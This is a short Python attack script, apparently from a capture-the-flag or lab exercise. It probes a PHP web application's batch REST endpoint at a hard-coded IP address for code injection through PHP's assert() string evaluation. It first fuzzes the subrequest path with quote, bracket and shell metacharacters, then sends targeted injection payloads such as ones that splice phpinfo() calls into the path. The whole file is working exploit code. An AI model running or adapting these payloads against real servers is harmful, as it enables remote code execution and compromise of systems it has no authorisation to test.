# -*- coding: utf-8 -*-
"""Probe assert() string-eval hypothesis: inject PHP syntax into subrequest path."""
import requests, re, json
B = "http://110.42.47.164:32092"
URL = B + "/lp-json/lp/v2/batch"
S = requests.Session(); S.headers.update({"Connection": "close"})

def batch(reqs, **kw):
    for _ in range(3):
        try:
            r = S.post(URL, json={"requests": reqs}, timeout=20, **kw)
            return r
        except Exception:
            pass
    return None

def show(tag, paths):
    r = batch([{"path": p} for p in paths])
    if r is None:
        print(tag, "NO RESPONSE"); return
    body = r.text
    # trim giant html
    b = re.sub(r"\s+", " ", body)
    print("--- %s  http=%s len=%d" % (tag, r.status_code, len(body)))
    print("    ", b[:1200])
    print()

cases = {
    "quote_single": "ping'",
    "quote_double": 'ping"',
    "paren": "ping)",
    "semi": "ping;",
    "dollar": "ping$",
    "backslash": "ping\\",
    "hash": "ping#",
    "newline": "ping\n",
    "sq_bracket": "ping']",
    "backtick": "ping`",
    "curly": "ping}",
    "eq": "ping=",
}
for k, v in cases.items():
    show(k, [v])

print("=== targeted injection attempts ===")
inj = [
    "ping'.",
    "'",
    "')",
    "' ) ;",
    "ping' && 1",
    "ping'.(1).'",
    "ping'.phpinfo().'",
    "ping',phpinfo(),'",
    "ping\"",
    "ping\\'",
]
for p in inj:
    show("INJ %r" % p, [p])
